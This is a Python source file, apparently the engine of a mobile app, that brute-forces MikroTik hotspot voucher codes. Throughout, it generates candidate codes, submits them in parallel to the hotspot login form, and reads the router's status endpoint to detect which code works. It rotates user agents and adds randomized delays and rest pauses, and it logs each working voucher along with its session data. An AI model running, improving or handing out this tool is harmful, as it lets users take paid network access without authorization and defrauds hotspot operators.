#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MikroTik Voucher Finder - Core Engine V15
يُستخدم من واجهة KivyMD
"""

import os
import re
import json
import time
import random
import asyncio
import sqlite3
import contextlib
from urllib.parse import urlparse
from datetime import datetime

import aiohttp
from bs4 import BeautifulSoup

STATUS_PATH = "/status?var=callBack"
REQUEST_TIMEOUT = 15
STATUS_TIMEOUT = 3
RETRY_ATTEMPTS = 2
RETRY_DELAY = 0.3
RAPID_CHECKS = [0.0, 0.15, 0.4]
FRESH_UPTIME_SECONDS = 15

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; SM-A515F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
]


def is_logged_in(value):
    if isinstance(value, bool):
        return value
    return str(value).strip().lower() in ("yes", "true", "1", "on")


def status_is_active(st):
    if not st or not isinstance(st, dict):
        return False
    if not is_logged_in(st.get("logged_in")):
        return False
    ip = str(st.get("ip", "")).strip()
    uptime = str(st.get("uptime", "")).strip()
    user = str(st.get("username", "")).strip()
    if user and user not in ("-", "N/A"):
        return True
    if ip and ip != "-" and uptime and uptime not in ("-", ""):
        return True
    return False


def get_status_username(st):
    if not st:
        return None
    user = str(st.get("username", "")).strip()
    if user and user not in ("-", "N/A", "---", ""):
        return user
    return None


def parse_uptime_seconds(s):
    if not s:
        return -1
    m = re.match(r'(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$', str(s).strip())
    if not m:
        return -1
    d = int(m.group(1) or 0)
    h = int(m.group(2) or 0)
    mi = int(m.group(3) or 0)
    sec = int(m.group(4) or 0)
    return d * 86400 + h * 3600 + mi * 60 + sec


def human_bytes(n):
    try:
        v = float(n)
    except (TypeError, ValueError):
        return "0 B"
    units = ["B", "KB", "MB", "GB", "TB"]
    i = 0
    while v >= 1024 and i < len(units) - 1:
        v /= 1024.0
        i += 1
    return f"{v:.2f} {units[i]}"


def safe_json(text):
    if not text:
        return None
    try:
        return json.loads(text)
    except Exception:
        pass
    s, e = text.find("{"), text.rfind("}")
    if s != -1 and e > s:
        try:
            return json.loads(text[s:e + 1])
        except Exception:
            return None
    return None


def clean_url(raw):
    raw = (raw or "").strip()
    if not raw:
        return ""
    if not raw.lower().startswith(("http://", "https://")):
        raw = "http://" + raw
    raw = re.sub(r"/ilogin", "/login", raw, flags=re.IGNORECASE)
    raw = raw.split("#")[0].split("?")[0]
    return raw


def sanitize_name(name):
    name = (name or "").strip()
    if not name:
        return ""
    name = re.sub(r"[^A-Za-z0-9._-]", "_", name)
    name = re.sub(r"[._-]{2,}", "_", name)
    return name.strip("._-") or ""


class Database:
    def __init__(self, path):
        self.conn = sqlite3.connect(path, check_same_thread=False)
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS attempted (
                number TEXT PRIMARY KEY,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        self.conn.commit()
        self._cache = set()
        for row in self.conn.execute("SELECT number FROM attempted"):
            self._cache.add(row[0])

    def add(self, v):
        if v in self._cache:
            return
        self._cache.add(v)
        with contextlib.suppress(Exception):
            self.conn.execute("INSERT OR IGNORE INTO attempted(number) VALUES (?)", (v,))
            self.conn.commit()

    def exists(self, v):
        return v in self._cache

    def count(self):
        return len(self._cache)

    def close(self):
        with contextlib.suppress(Exception):
            self.conn.close()


class Finder:
    def __init__(self, url, prefix="", suffix="", var_digits=6, max_attempts=10000,
                 parallel=10, wait_delay=0.5, allowed_digits="",
                 relax_mode=False, network_name=None, data_dir=".",
                 on_progress=None, on_found=None, on_log=None, on_finish=None):
        self.raw_url = clean_url(url).rstrip("/")
        parsed = urlparse(self.raw_url)
        self.router_host = parsed.hostname or "t.net"
        self.scheme = parsed.scheme or "http"
        self.base = f"{self.scheme}://{self.router_host}"

        slug = sanitize_name(network_name) if network_name else (sanitize_name(self.router_host) or "default")
        self.network_slug = slug
        self.data_dir = data_dir
        self.db_file = os.path.join(data_dir, f"history_{slug}.db")
        self.output_file = os.path.join(data_dir, f"valid_{slug}.txt")

        self.prefix = prefix or ""
        self.suffix = suffix or ""
        self.var_digits = max(1, int(var_digits))
        self.max_attempts = max(1, int(max_attempts))
        self.parallel = max(1, min(20, int(parallel)))
        self.wait_delay = max(0.0, min(2.0, float(wait_delay)))
        self.allowed_digits = "".join(sorted(set(c for c in (allowed_digits or "") if c.isdigit()))) or "0123456789"
        self.relax_mode = bool(relax_mode)

        self.on_progress = on_progress or (lambda *a, **k: None)
        self.on_found = on_found or (lambda *a, **k: None)
        self.on_log = on_log or (lambda *a, **k: None)
        self.on_finish = on_finish or (lambda *a, **k: None)

        self.db = Database(self.db_file)
        self.login_url = f"{self.base}/login"
        self.form_data_template = {}
        self.sessions = {}
        self.result_lock = asyncio.Lock()

        self.total_attempts = self.db.count()
        self.error_count = 0
        self.start_time = None
        self.stop_event = asyncio.Event()
        self.pause_event = asyncio.Event()
        self.pause_event.set()
        self.found_voucher = None
        self.current_voucher = None
        self.last_status = {}
        self.debug_count = 0
        self.since_rest = 0
        self.recent_valid = []

        self.queue = asyncio.Queue(maxsize=self.parallel * 5)
        self.workers = []

    async def init_session(self):
        for i in range(self.parallel):
            connector = aiohttp.TCPConnector(limit=4, limit_per_host=4, ttl_dns_cache=300, ssl=False)
            cookie_jar = aiohttp.CookieJar(unsafe=True)
            self.sessions[i] = aiohttp.ClientSession(
                connector=connector,
                timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT),
                cookie_jar=cookie_jar,
            )

    async def close_session(self):
        for s in self.sessions.values():
            if s:
                with contextlib.suppress(Exception):
                    await s.close()
        self.sessions.clear()
        self.db.close()

    def _ua(self):
        return random.choice(USER_AGENTS)

    async def _get_with_retry(self, url, wid=0, **kwargs):
        last_exc = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                kwargs["headers"] = {"User-Agent": self._ua(), **kwargs.get("headers", {})}
                async with self.sessions[wid].get(url, ssl=False, **kwargs) as resp:
                    text = await resp.text()
                    return resp, text
            except Exception as e:
                last_exc = e
                if attempt < RETRY_ATTEMPTS - 1:
                    await asyncio.sleep(RETRY_DELAY)
        raise last_exc if last_exc else RuntimeError("unknown")

    async def _post_with_retry(self, url, wid=0, **kwargs):
        last_exc = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                kwargs["headers"] = {"User-Agent": self._ua(), **kwargs.get("headers", {})}
                async with self.sessions[wid].post(url, ssl=False, **kwargs) as resp:
                    code = resp.status
                    location = resp.headers.get("Location", "")
                    body = await resp.text()
                    return code, location, body
            except Exception as e:
                last_exc = e
                if attempt < RETRY_ATTEMPTS - 1:
                    await asyncio.sleep(RETRY_DELAY)
        raise last_exc if last_exc else RuntimeError("unknown")

    async def get_status_raw(self, wid=0):
        url = f"{self.base}{STATUS_PATH}"
        try:
            resp, text = await self._get_with_retry(
                url, wid=wid,
                timeout=aiohttp.ClientTimeout(total=STATUS_TIMEOUT),
                allow_redirects=False,
                headers={
                    "Accept": "application/json, text/plain, */*",
                    "X-Requested-With": "XMLHttpRequest",
                    "Cache-Control": "no-cache",
                },
            )
            return safe_json(text), text
        except Exception as e:
            return None, f"EXC: {e}"

    async def get_status(self, wid=0):
        data, _ = await self.get_status_raw(wid=wid)
        return data

    def _save_result(self, voucher, status):
        line = (
            f"[{datetime.now()}] Voucher: {voucher} | "
            f"IP: {status.get('ip','-')} | "
            f"Uptime: {status.get('uptime','-')} | "
            f"Left: {status.get('session_time_left','-')} | "
            f"RX: {human_bytes(status.get('bytes_in',0))} | "
            f"TX: {human_bytes(status.get('bytes_out',0))}\n"
        )
        with open(self.output_file, "a", encoding="utf-8") as f:
            f.write(line)

    async def extract_form(self):
        candidates = [self.raw_url, f"{self.base}/", f"{self.base}/index.html",
                      f"{self.base}/login.html", f"{self.base}/login"]
        found = None
        for url in candidates:
            try:
                resp, html = await self._get_with_retry(url, wid=0, allow_redirects=True)
                if resp.status != 200:
                    continue
                soup = BeautifulSoup(html, "html.parser")
                form = soup.find("form")
                if form:
                    found = (str(resp.url), form)
                    break
            except Exception:
                pass
        if not found:
            return False
        final_url, form = found
        for inp in form.find_all("input"):
            if inp.get("name"):
                self.form_data_template[inp["name"]] = inp.get("value", "")
        self.form_data_template.setdefault("username", "")
        self.form_data_template.setdefault("password", "")
        self.form_data_template.setdefault("popup", "true")
        self.form_data_template["dst"] = self.base + "/"
        return True

    def generate_voucher(self):
        allowed = list(self.allowed_digits)
        max_val = 10 ** self.var_digits - 1
        if self.db.count() >= (max_val + 1):
            return None
        for _ in range(60):
            digits = "".join(random.choice(allowed) for _ in range(self.var_digits))
            v = f"{self.prefix}{digits}{self.suffix}"
            if not self.db.exists(v):
                self.db.add(v)
                return v
        if len(allowed) == 10:
            for num in range(max_val + 1):
                v = f"{self.prefix}{str(num).zfill(self.var_digits)}{self.suffix}"
                if not self.db.exists(v):
                    self.db.add(v)
                    return v
        return None

    async def producer(self):
        sent = 0
        while sent < self.max_attempts and not self.stop_event.is_set():
            await self.pause_event.wait()
            v = self.generate_voucher()
            if v is None:
                break
            await self.queue.put(v)
            sent += 1
        await self.queue.put(None)

    async def try_login(self, voucher, wid=0, debug=False):
        before = await self.get_status(wid=wid)
        before_active = status_is_active(before)
        before_uptime_str = str(before.get("uptime", "")).strip() if before else ""
        before_uptime = parse_uptime_seconds(before_uptime_str)

        try:
            self.sessions[wid].cookie_jar.update_cookies(
                {"username": voucher, "password": ""},
                response_url=aiohttp.client.URL(self.base + "/")
            )
        except Exception:
            pass

        data = self.form_data_template.copy()
        data["username"] = voucher
        data["password"] = ""
        data["dst"] = self.base + "/"

        try:
            await self._post_with_retry(
                self.login_url, wid=wid, data=data, allow_redirects=False,
                headers={
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Referer": self.raw_url,
                    "Origin": self.base,
                },
            )
        except Exception:
            pass

        for i, wait in enumerate(RAPID_CHECKS):
            if i > 0:
                await asyncio.sleep(wait - RAPID_CHECKS[i - 1])
            st = await self.get_status(wid=wid)
            if not st:
                continue
            u = get_status_username(st)
            now_active = status_is_active(st)
            now_uptime = parse_uptime_seconds(str(st.get("uptime", "")))
            if u and u == voucher:
                return True, st
            if now_active:
                if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                    return True, st
                if not before_active and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                    return True, st
            if now_active and not before_active:
                return True, st

        try:
            get_url = f"{self.base}/login?username={voucher}&password=&dst={self.base}/"
            await self._get_with_retry(get_url, wid=wid, allow_redirects=False,
                                       headers={"Referer": self.raw_url})
        except Exception:
            pass
        await asyncio.sleep(0.4)
        st = await self.get_status(wid=wid)
        if st and status_is_active(st):
            u = get_status_username(st)
            if u and u == voucher:
                return True, st
            now_uptime = parse_uptime_seconds(str(st.get("uptime", "")))
            if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                return True, st
            if not before_active and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                return True, st
        return False, None

    async def worker(self, wid):
        with contextlib.suppress(Exception):
            await self._get_with_retry(self.raw_url, wid=wid)

        while not self.stop_event.is_set():
            await self.pause_event.wait()
            try:
                voucher = await asyncio.wait_for(self.queue.get(), timeout=0.5)
            except asyncio.TimeoutError:
                continue
            if voucher is None:
                self.queue.task_done()
                break

            self.current_voucher = voucher
            self.debug_count += 1
            is_debug = self.debug_count <= 2

            if self.wait_delay > 0:
                await asyncio.sleep(random.uniform(self.wait_delay * 0.7, self.wait_delay))

            if self.relax_mode:
                self.since_rest += 1
                if self.since_rest >= 50:
                    self.since_rest = 0
                    self.on_log("💤 استراحة 3s بعد 50 محاولة")
                    await asyncio.sleep(3)

            self.total_attempts += 1
            if is_debug:
                self.on_log(f"محاولة #{self.debug_count}: {voucher}")

            try:
                success, status = await self.try_login(voucher, wid=wid, debug=is_debug)
            except Exception:
                self.error_count += 1
                success, status = False, None

            if success:
                async with self.result_lock:
                    if self.found_voucher is not None:
                        self.queue.task_done()
                        return
                    self.found_voucher = voucher
                    if isinstance(status, dict):
                        self.last_status = status
                    self._save_result(voucher, self.last_status or {})
                    self.recent_valid.append({
                        "voucher": voucher,
                        "status": self.last_status or {},
                        "time": datetime.now().strftime("%H:%M:%S"),
                    })
                    self.recent_valid = self.recent_valid[-8:]
                    self.on_found(voucher, self.last_status or {}, list(self.recent_valid))
                    self.stop_event.set()
                    while not self.queue.empty():
                        with contextlib.suppress(Exception):
                            self.queue.get_nowait()
                            self.queue.task_done()
                self.queue.task_done()
                return

            self.queue.task_done()

    async def reporter(self):
        while not self.stop_event.is_set():
            elapsed = time.time() - self.start_time if self.start_time else 0
            rate = self.total_attempts / elapsed if elapsed > 0 else 0
            self.on_progress(self.total_attempts, self.max_attempts, rate,
                             self.current_voucher or "---", self.error_count)
            await asyncio.sleep(0.4)
        self.on_progress(self.total_attempts, self.max_attempts, 0,
                         self.current_voucher or "---", self.error_count)

    def pause(self):
        self.pause_event.clear()

    def resume(self):
        self.pause_event.set()

    def stop(self):
        self.stop_event.set()
        self.pause_event.set()

    async def run(self):
        self.on_log(f"[*] الرابط: {self.raw_url}")
        self.on_log(f"[*] الشبكة: {self.network_slug}")
        self.on_log(f"[*] العمال: {self.parallel}")

        await self.init_session()

        init_status, _ = await self.get_status_raw(wid=0)
        if init_status and isinstance(init_status, dict):
            uname = get_status_username(init_status)
            if status_is_active(init_status) and uname:
                self.on_log(f"[!] يوجد كرت مسجل مسبقاً: {uname}")
                self._save_result(uname, init_status)
                self.found_voucher = uname
                self.last_status = init_status
                self.recent_valid.append({
                    "voucher": uname,
                    "status": init_status,
                    "time": datetime.now().strftime("%H:%M:%S"),
                })
                self.on_found(uname, init_status, list(self.recent_valid))
                await self.close_session()
                self.on_finish("already_logged_in")
                return

        if not await self.extract_form():
            self.on_log("[-] فشل استخراج النموذج")
            await self.close_session()
            self.on_finish("form_error")
            return

        self.start_time = time.time()
        self.on_log("[+] بدء التخمين...")

        producer_task = asyncio.create_task(self.producer())
        ui_task = asyncio.create_task(self.reporter())
        self.workers = [asyncio.create_task(self.worker(i)) for i in range(self.parallel)]

        await self.stop_event.wait()

        for t in self.workers:
            if not t.done():
                t.cancel()
        with contextlib.suppress(asyncio.CancelledError):
            await asyncio.gather(*self.workers, return_exceptions=True)
        for t in [producer_task, ui_task]:
            if not t.done():
                t.cancel()
        with contextlib.suppress(asyncio.CancelledError):
            await asyncio.gather(producer_task, ui_task, return_exceptions=True)

        await self.close_session()
        if self.found_voucher:
            self.on_finish("found")
        else:
            self.on_finish("stopped")
